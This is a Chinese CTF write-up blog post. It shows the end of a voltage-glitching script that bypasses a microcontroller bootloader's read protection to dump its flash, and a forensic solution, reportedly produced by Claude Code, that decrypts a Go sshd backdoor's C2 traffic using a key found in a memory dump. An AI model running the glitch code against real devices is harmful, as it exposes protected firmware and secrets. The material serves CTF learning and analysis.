        ps_dev.gpio(GPIO.GPIO1, 1)
        time.sleep(BOOT_T)

        # 配置引擎
        ps_dev.engine_cfg(
            Engine.E1,
            [(0, delay), (1, pulse), (0, 1)],
            TRIGGER_MODE.RISE, 1, 6
        )

        # 同步
        s.reset_input_buffer()
        s.write(b'\x7f')
        sync = s.read(1)
        if sync != b'\x79':
            cnt["sf"] += 1
            continue

        # arm → 发命令 (触发毛刺)
        ps_dev.arm(Engine.E1)
        s.write(b'\x11\xee')
        cmd = s.read(1)

        if not cmd:
            cnt["nr"] += 1
            tag = "nr"
        elif cmd == b'\x1f':
            cnt["nack"] += 1
            tag = "nack"
        else:
            if cmd != b'\x79':
                cnt["anom"] += 1
            tag = f"0x{cmd.hex()}"

        # ── 核心: 无论 cmd 响应, 都盲发地址 ──
        s.write(gen_addr(FLASH_BASE))
        addr_ack = s.read(1)

        if addr_ack == b'\x79':
            cnt["bypass"] += 1
            log(f"\n  [{i}] BYPASS! d={delay} p={pulse} cmd={tag} → addr=0x79")

            # 尝试读取 flash
            data, ok = try_read_full(s, f"[{i}]")

            if ok and data:
                cnt["full"] += 1
                log(f"\n{'='*60}")
                log(f"  [!!!] COMPLETE FLASH DUMP at #{i}")
                log(f"  delay={delay}, pulse={pulse}")
                log(f"{'='*60}")
                show_hexdump(data, FLASH_BASE)

                # ASCII 提取
                printable = ''.join(chr(b) if 32 <= b < 127 else '.' for b in data)
                log(f"\n  ASCII: {printable}")

                with open("flash_dump_final.bin", "wb") as f:
                    f.write(data)
                log(f"  Saved {len(data)} bytes to flash_dump_final.bin")

                # 尝试继续读更多块
                all_data = bytearray(data)
                addr = FLASH_BASE + len(data)
                for _ in range(15):  # 最多再读 15 块
                    s.write(gen_addr(addr))
                    a = s.read(1)
                    if a != b'\x79':
                        break
                    s.write(bytes([BLOCK_SIZE, BLOCK_SIZE ^ 0xFF]))
                    sa = s.read(1)
                    if sa != b'\x79':
                        break
                    s.timeout = 2.0
                    extra = s.read(BLOCK_SIZE + 1)
                    s.timeout = 0.5
                    if not extra:
                        break
                    all_data.extend(extra)
                    addr += len(extra)
                    if all(b == 0xFF for b in extra):
                        break

                if len(all_data) > len(data):
                    with open("flash_dump_full.bin", "wb") as f:
                        f.write(all_data)
                    log(f"  Extended dump: {len(all_data)} bytes → flash_dump_full.bin")

                elapsed = time.time() - start
                log(f"\n  Completed in {i} attempts, {elapsed:.1f}s")
                break
            else:
                log(f"  Bypass but read failed, continuing...")

                # 尝试: 不带毛刺重新读一次
                s.reset_input_buffer()
                s.write(b'\x7f')
                rs = s.read(1)
                if rs == b'\x79':
                    s.write(b'\x11\xee')
                    rc = s.read(1)
                    log(f"  Clean retry: sync=0x79, cmd=0x{rc.hex() if rc else 'none'}")
                    if rc == b'\x79':
                        s.write(gen_addr(FLASH_BASE))
                        ra = s.read(1)
                        if ra == b'\x79':
                            data2, ok2 = try_read_full(s, "clean")
                            if ok2 and data2:
                                cnt["full"] += 1
                                log(f"\n  [!!!] CLEAN READ SUCCESS!")
                                show_hexdump(data2, FLASH_BASE)
                                with open("flash_dump_final.bin", "wb") as f:
                                    f.write(data2)
                                break

        # 进度
        if i <= 10 or i % 200 == 0:
            e = time.time() - start
            r = i / e if e > 0 else 0
            log(f"  [{i:5d}] d={delay:4d} p={pulse:2d} {tag:<6s} | n={cnt['nack']} a={cnt['anom']} nr={cnt['nr']} bp={cnt['bypass']} ok={cnt['full']} | {r:.1f}/s")

    else:
        e = time.time() - start
        log(f"\n  Exhausted {MAX_ATTEMPTS} in {e:.1f}s | {cnt}")

    s.close()
    LOG_FILE.close()

if __name__ == "__main__":
    main()
```

攻击成功效果（这个数据是我后面重新写的，我也不知道当初的数据是啥样的了）

![image-20260404200210803](./images/13.webp)

![image-20260404200139006](./images/14.webp)

实在是拖了很久，不过终于是将他顺利完成了，也算是了却一个小小的心事吧）

## SSHD

题目附件提供了一个流量包，一个名为sshd的elf程序，一个sshd的进程内存镜像

不难看出是一个结合流量分析+内存分析+逆向分析的题目

那么一上来肯定是进行简单的逆向分析，看看elf程序里都搞了什么

丢进ida查看字符串就会发现他上了一个upx，没有进行什么修改，所以直接用`upx -d`脱壳即可

![image-20260327171350670](./images/15.webp)

脱壳后，重新将程序丢进ida，不难发现这大概率就是一个go编译的二进制程序

![image-20260327171635040](./images/16.png)

后面的步骤，就轮到cc出马了，我们先通过`ida no mcp`插件将elf程序的数据全部导出

然后将其与附件放在一个目录中，再通过claude code直接分析即可，提示词如下

```gdscript3
目录里是一道ctf的misc困难题目，其中夹带了reverse也就是逆向分析，附件分别为一个pcapng流量包，dmp内存镜像文件，以及sshd-fixed这是一个我已经把upx脱掉的程序，好像是go编译的，我通过插件将里面的函数及大部分数据信息导出了，放在export-for-ai目录里，所以逆向的部分可以优先直接分析目录里的内容，请先用uv init初始化项目，然后用uv管理和运行python程序，uv pip install你需要的库，uv run对应的python脚本，环境中还配置了tshark，可以结合分析流量包。GoReSym.exe不是附件，是一个工具，用于go的符号表恢复，使用说明为README.md，请自行阅读分析，可以先看看需不需要恢复符号表再决定是否使用。将题目的信息实时存入记忆以免丢失进度，帮我分析出如何解出flag，格式为flag{}
```

这边放出cc最后给我的wp

**附件**：

| 文件 | 大小 | 说明 |
| --- | --- | --- |
| `chall.pcapng` | 376 KB | 网络流量抓包 |
| `sshd.dmp` | 1.74 GB | ELF 64-bit core dump（sshd 进程内存镜像） |
| `sshd-fixed` | 10.7 MB | 已脱壳的可疑 sshd 二进制（Go 编译，ELF 64-bit） |

### 1. 逆向分析：识别 Go 后门二进制

#### 1.1 基本信息

```bash
file sshd-fixed
# ELF 64-bit LSB executable, x86-64, dynamically linked, stripped
```

通过 IDA Pro + Go 分析插件加载后，识别关键特征：

- **Go 编译**：导出符号含 `crosscall2`, `_cgo_panic`, `_cgo_topofstack`（CGo 桥接函数）
- **UPX 加壳**：已预先脱壳
- **符号高度混淆**：包名和函数名全部随机化

#### 1.2 混淆包名还原

通过分析字符串表和函数调用关系，还原关键包的对应关系：

| 混淆名 | 真实用途 |
| --- | --- |
| `s1qEwJlVe` | `crypto/ecdh` — X25519/ECDH 密钥交换 |
| `aWhkKW4af_XK` | HPKE（混合公钥加密，RFC 9180） |
| `mIRWHSnur88` | AEAD 密码套件注册（ChaCha20-Poly1305 / AES-GCM） |
| `yiejMe2hf` | 自定义 TLS 层（Handshake, Write 等） |
| `wUGBqQEE0G7` | TLS 密钥调度（HandshakeSecret, MasterSecret 等） |
| `WGF5aW3w` | 协议消息类型定义 |

#### 1.3 LGLO 协议核心函数

在地址 `0x998300` 处的大型函数（因复杂度过高无法反编译）是协议状态机核心。通过 raw bytecode 分析：

**协议魔术字校验**（0x9983A0）：

```asm
mov   edx, [rdx]           ; 读取 4 字节
bswap edx                  ; 大端 → 小端
cmp   edx, 0x4C474C4F      ; 比较 "LGLO"
je    <protocol_handler>    ; 匹配则进入协议处理
```

**写入 LGLO 响应头**（0x998E20）：

```asm
mov   dword [rax], 0x4F4C474C  ; 写入 "LGLO" magic
; ... 后续写入大端长度字段
bswap edx
mov   [rax], edx               ; BE32 length
```

#### 1.4 加密层分析

二进制中包含两套 AEAD 实现：

| itab 地址 | NonceSize | Overhead | 实现 |
| --- | --- | --- | --- |
| `0xB4EBF8` | 12 | 16 | ChaCha20-Poly1305 |
| `0xB4EBC0` | 12 | 16 | AES-256-GCM |

密钥设置函数 `0x7EC8E0` 包含 44 字节混淆密钥缓冲区和 60 次迭代洗牌解混淆。

密钥交换使用 X25519 ECDH + HPKE ExtractAndExpand (HKDF-SHA256)。

#### 1.5 协议格式

```gdscript3
┌──────────┬──────────────┬──────────────────────┐
│ "LGLO"   │ Length (BE32) │ Encrypted Payload    │
│ 4 bytes  │ 4 bytes      │ variable length      │
└──────────┴──────────────┴──────────────────────┘

Encrypted Payload = Nonce(12B) || Ciphertext || GCM Tag(16B)
```

加密通道建立后，内部使用 `hashicorp/yamux` 多路复用。

### 2. 流量分析

#### 2.1 基本信息

```bash
tshark -r chall.pcapng -q -z conv,tcp
```

```
172.10.10.128:2222 <-> 172.10.10.1:5817
  2589 packets, 292 KB, duration ~135s
```

- **服务端**：172.10.10.128:2222（运行恶意 sshd）
- **客户端**：172.10.10.1:5817（C2 控制端）
- 单一 TCP 连接

#### 2.2 提取原始载荷

```bash
tshark -r chall.pcapng -Y "tcp.payload" \
  -T fields -e frame.number -e ip.src -e tcp.srcport -e tcp.len -e tcp.payload \
  > all_packets.txt
```

#### 2.3 协议消息统计

所有 payload 熵值为 8.00 bits（全加密），零重复。消息尺寸分布：

| 尺寸 | 数量 | 含义 |
| --- | --- | --- |
| 40B | ~1887 | yamux 控制帧（12B 明文 + 12B nonce + 16B tag） |
| 29B | 466 | 短应答帧（1B 明文） |
| 49B | 233 | 客户端命令帧（21B 明文） |
| 85B | 233 | 服务器响应帧（57B 明文 beacon） |
| 其他 | ~26 | HTTP 请求/响应等大数据帧 |

### 3. 密钥提取：从内存转储中暴力搜索

#### 3.1 分析思路

核心洞察：**`sshd.dmp` 是 core dump（ELF 格式），包含进程运行时的完整内存**。会话密钥一定存在于某个内存区域中。

#### 3.2 关键发现 — prepended nonce 模式

经过多轮尝试（ChaCha20-Poly1305 零 nonce、计数器 nonce、HPKE 派生 nonce 等全部失败后），突破性发现是：

> **40 字节 payload = 12 字节 nonce（前置） + 12 字节明文 + 16 字节 GCM tag**

也就是说 nonce 不是外部派生的，而是直接嵌入在每条消息的前 12 字节。这是 AES-256-GCM 而非 ChaCha20-Poly1305！

#### 3.3 暴力搜索密钥

在 1.74 GB 内存中每 8 字节对齐搜索 32 字节候选密钥，尝试 AES-256-GCM 解密第一条消息（prepended nonce 模式）：

```python
#!/usr/bin/env python3
"""
search_keys14.py — 在 sshd.dmp 中暴力搜索 AES-256-GCM 密钥
关键突破: payload 前 12 字节为 GCM nonce，后续为密文+tag
"""
import struct, os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

DUMP_FILE = "sshd.dmp"

def main():
    # 第一条客户端消息（40 字节）
    first_client = bytes.fromhex(
        "1689cdadd644dbb9c12c9d5ade02de02"
        "042ecefd4eb00891e848055cdcb2f406"
        "17adf0184a762393"
    )
    # 拆分: 前 12 字节 = nonce, 后 28 字节 = ciphertext + 16B tag
    nonce = first_client[:12]
    ct_and_tag = first_client[12:]

    file_size = os.path.getsize(DUMP_FILE)
    CHUNK = 32 * 1024 * 1024  # 32MB 分块读取

    with open(DUMP_FILE, 'rb') as f:
        offset = 0
        tested = 0
        while offset < file_size:
            f.seek(offset)
            data = f.read(min(CHUNK + 32, file_size - offset))
            if len(data) < 32:
                break

            for i in range(0, len(data) - 32, 8):
                key = data[i:i+32]
                # 跳过低熵块
                if len(set(key)) < 12:
                    continue
                tested += 1

                # 尝试 AES-256-GCM 解密
                try:
                    cipher = AESGCM(key)
                    pt = cipher.decrypt(nonce, ct_and_tag, None)
                    addr = offset + i
                    print(f"\n*** AES-GCM KEY FOUND at offset 0x{addr:x}! ***")
                    print(f"Key: {key.hex()}")
                    print(f"Plaintext: {pt.hex()}")
                    return
                except:
                    pass

                if tested % 200000 == 0:
                    pct = (offset + i) * 100.0 / file_size
                    print(f"  {pct:.1f}% ({tested} tested)", flush=True)

            offset += CHUNK

if __name__ == "__main__":
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    main()
```

#### 3.4 密钥发现

搜索成功找到密钥：

```
*** AES-GCM KEY FOUND! ***
Key: 75067ed959f4a964eefe7566edd077ffbaee16e0aa85b984845e03e0d8fea119
```

##

### 4. 解密流量

#### 4.1 LGLO 帧解析器（关键坑点）

> **重要：LGLO 帧会跨 TCP 包分片！** 必须先将每个方向的 TCP payload 拼接成连续字节流，再解析 LGLO 帧。逐包解析会丢失跨包的大消息。

最终采用的解析方式 — 流拼接法：

```python
# 按方向拼接连续字节流
client_stream = b''
server_stream = b''
for pkt_num, direction, src_ip, src_port, length, raw in packets:
    if direction == "C->S":
        client_stream += raw
    else:
        server_stream += raw

def parse_lglo_stream(stream):
    """从连续字节流中解析 LGLO 帧"""
    messages = []
    pos = 0
    while pos < len(stream):
        if stream[pos:pos+4] == b'LGLO':
            pos += 4
            if pos + 4 > len(stream):
                break
            msg_len = struct.unpack('>I', stream[pos:pos+4])[0]
            pos += 4
            if pos + msg_len > len(stream):
                messages.append(stream[pos:])
                break
            messages.append(stream[pos:pos+msg_len])
            pos += msg_len
        else:
            pos += 1  # 跳过非 LGLO 数据
    return messages
```

#### 4.2 最终解密脚本（完整 EXP）

```python
#!/usr/bin/env python3
"""
final_solve.py — 完整 EXP: 从 pcapng 提取 → 解析 LGLO → 解密 AES-256-GCM → 找到 flag
用法: 先用 tshark 导出 all_packets.txt，然后运行本脚本
  tshark -r chall.pcapng -Y "tcp.payload" \
    -T fields -e frame.number -e ip.src -e tcp.srcport -e tcp.len -e tcp.payload \
    > all_packets.txt
  uv run python final_solve.py
"""
import struct
import os
import base64
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

PACKETS_FILE = "all_packets.txt"
KEY_HEX = "75067ed959f4a964eefe7566edd077ffbaee16e0aa85b984845e03e0d8fea119"

def parse_lglo_stream(stream):
    """从连续字节流中解析 LGLO 帧"""
    messages = []
    pos = 0
    while pos < len(stream):
        if stream[pos:pos+4] == b'LGLO':
            pos += 4
            if pos + 4 > len(stream):
                break
            msg_len = struct.unpack('>I', stream[pos:pos+4])[0]
            pos += 4
            if pos + msg_len > len(stream):
                messages.append(stream[pos:])
                break
            messages.append(stream[pos:pos+msg_len])
            pos += msg_len
        else:
            pos += 1
    return messages

def main():
    key = bytes.fromhex(KEY_HEX)
    cipher = AESGCM(key)

    # ---- Step 1: 读取 tshark 导出的原始包 ----
    with open(PACKETS_FILE, 'r') as f:
        lines = f.readlines()

    # 按方向拼接 TCP 字节流
    client_stream = b''
    server_stream = b''
    for line in lines:
        line = line.strip()
        if not line:
            continue
        parts = line.split('\t')
        if len(parts) < 5:
            continue
        src_port = int(parts[2])
        raw = bytes.fromhex(parts[4])
        if src_port == 5817:  # Client -> Server
            client_stream += raw
        else:  # Server -> Client
            server_stream += raw

    # ---- Step 2: 解析 LGLO 帧 ----
    client_msgs = parse_lglo_stream(client_stream)
    server_msgs = parse_lglo_stream(server_stream)
    print(f"[*] Client->Server LGLO messages: {len(client_msgs)}")
    print(f"[*] Server->Client LGLO messages: {len(server_msgs)}")

    # ---- Step 3: AES-256-GCM 解密 ----
    all_decrypted = []
    for label, msgs in [("C->S", client_msgs), ("S->C", server_msgs)]:
        for payload in msgs:
            if len(payload) < 28:  # 至少 12B nonce + 16B tag
                continue
            nonce = payload[:12]
            ct_tag = payload[12:]
            try:
                pt = cipher.decrypt(nonce, ct_tag, None)
                all_decrypted.append((label, pt))
            except Exception:
                pass

    print(f"[*] Total decrypted messages: {len(all_decrypted)}")

    # ---- Step 4: 提取有意义的数据 ----
    print("\n" + "=" * 70)
    print("Decrypted Data Messages (excluding yamux control frames):")
    print("=" * 70)

    flag_found = False
    for direction, pt in all_decrypted:
        if len(pt) <= 12:
            continue  # 跳过 yamux 控制帧

        text = pt.decode('utf-8', errors='replace')
        ascii_safe = ''.join(c if 32 <= ord(c) < 127 else '.' for c in text)

        # 打印非重复的有意义消息
        if 'HTTP' in text or 'GET' in text or 'flag' in text.lower() \
                or len(pt) > 60:
            print(f"\n[{direction}] ({len(pt)} bytes):")
            print(f"  {text[:500]}")

        # 搜索 base64 编码的 flag
        if 'ZmxhZ' in text:
            print(f"\n{'='*70}")
            print(f"[!] Found Base64-encoded flag!")
            b64_str = text.strip()
            decoded = base64.b64decode(b64_str).decode()
            print(f"[!] Base64: {b64_str}")
            print(f"[!] Decoded: {decoded}")
            print(f"{'='*70}")
            flag_found = True

    if not flag_found:
        # 备用: 搜索所有明文
        full = b''.join(pt for _, pt in all_decrypted)
        if b'ZmxhZ' in full:
            idx = full.find(b'ZmxhZ')
            # 往后找到 base64 边界
            end = idx
            while end < len(full) and full[end:end+1] in \
                    b'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=':
                end += 1
            b64 = full[idx:end].decode()
            print(f"\n[!] Flag (base64): {b64}")
            print(f"[!] Flag (decoded): {base64.b64decode(b64).decode()}")

if __name__ == "__main__":
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    main()
```

##

### 5. 解密结果：还原攻击场景

解密后的流量完整还原了攻击者通过后门进行的操作：

#### 5.1 通信架构

```
┌──────────────┐    LGLO/AES-GCM     ┌──────────────┐
│  C2 控制端   │◄══════════════════►│  受害机(sshd) │
│ 172.10.10.1  │    yamux 多路复用    │172.10.10.128  │
│              │                      │  :2222        │
└──────┬───────┘                      └──────┬───────┘
       │                                     │
       │  通过 yamux 隧道转发：               │
       │  1. SMB 探测 (445)                  │
       │  2. HTTP 浏览器指纹 (7680)          │
       │  3. curl 文件窃取 (8000)            │
       └─────────────────────────────────────┘
```

#### 5.2 解密出的关键 HTTP 通信

**C2 → 受害机（通过 curl/8.15.0）**：

```http
GET / HTTP/1.1
Host: 192.168.219.134:8000
User-Agent: curl/8.15.0
```

**受害机响应（Python SimpleHTTPServer）**：

```html
<h1>Directory listing for /</h1>
<li><a href="secret/">secret/</a></li>
<li><a href="tmp/">tmp/</a></li>
```

```http
GET /secret/ HTTP/1.1
```

→ 发现 `secret.txt`

```http
GET /secret/secret.txt HTTP/1.1
```

→ 响应内容（68 字节）：

```
ZmxhZ3t5MHVfNFIzXzRfTTQ1NzNyXzBGX1IzdjNSMjMhIzFmZjg4YzY5OTA1YTBhZDR9
```

#### 5.3 Base64 解码

```python
>>> import base64
>>> base64.b64decode("ZmxhZ3t5MHVfNFIzXzRfTTQ1NzNyXzBGX1IzdjNSMjMhIzFmZjg4YzY5OTA1YTBhZDR9").decode()
'flag{y0u_4R3_4_M4573r_0F_R3v3R23!#1ff88c69905a0ad4}'
```

### **完整攻击链**：

```
逆向分析 sshd-fixed（Go 后门）
    → 识别 LGLO 自定义协议格式
    → 分析加密方式为 AES-256-GCM
    → 从 sshd.dmp 内存转储暴力搜索 AES-256-GCM 密钥
    → 用 tshark 提取流量并解析 LGLO 帧
    → 解密还原 yamux 多路复用隧道中的 HTTP 通信
    → Base64 解码 secret.txt 获得 flag
```

最终本题目在零人工介入的情况下，由claude opus4.6在两个多小时的努力下顺利解出

## 小小的感慨与总结

其实当初final赛后，就挺想来复现了，还特地拉了个小群说是来解一下，但是最后也是因为各种原因（比如我比较懒）一直搁置了，直到今年，ai浪潮汹涌袭来，ctf圈已经来到了一个新的时代。我也是在某天晚上，突然想起来说，既然现在ai那么强，那么他可不可以直接解出以前解不出的题呢，遂重新捡起了final的赛题，并进行了必要的复现。

“古法已死，新王当立”，如今的赛场上已经遍地是agent的踪迹，一场比赛结束，收上来的wp也很难看出一丝人味。现在的ai真的太强了，选手们用来分析附件的时间，ai已经能把题目做出来了，实话说这真的很打击选手的积极性（我的小登们都道心破碎了）。但我们都知道这大趋势已经不可逆转，ai只会越来越强，古法安全的时代真的已经在慢慢翻篇了，ctf总有一天也会走到尽头，或许会有新的形式替代它也说不定。

也许与自己和解，尝试拥抱新法，转变思路，才是现在最好的出路罢。

好怀念以前无所不能的自己啊）
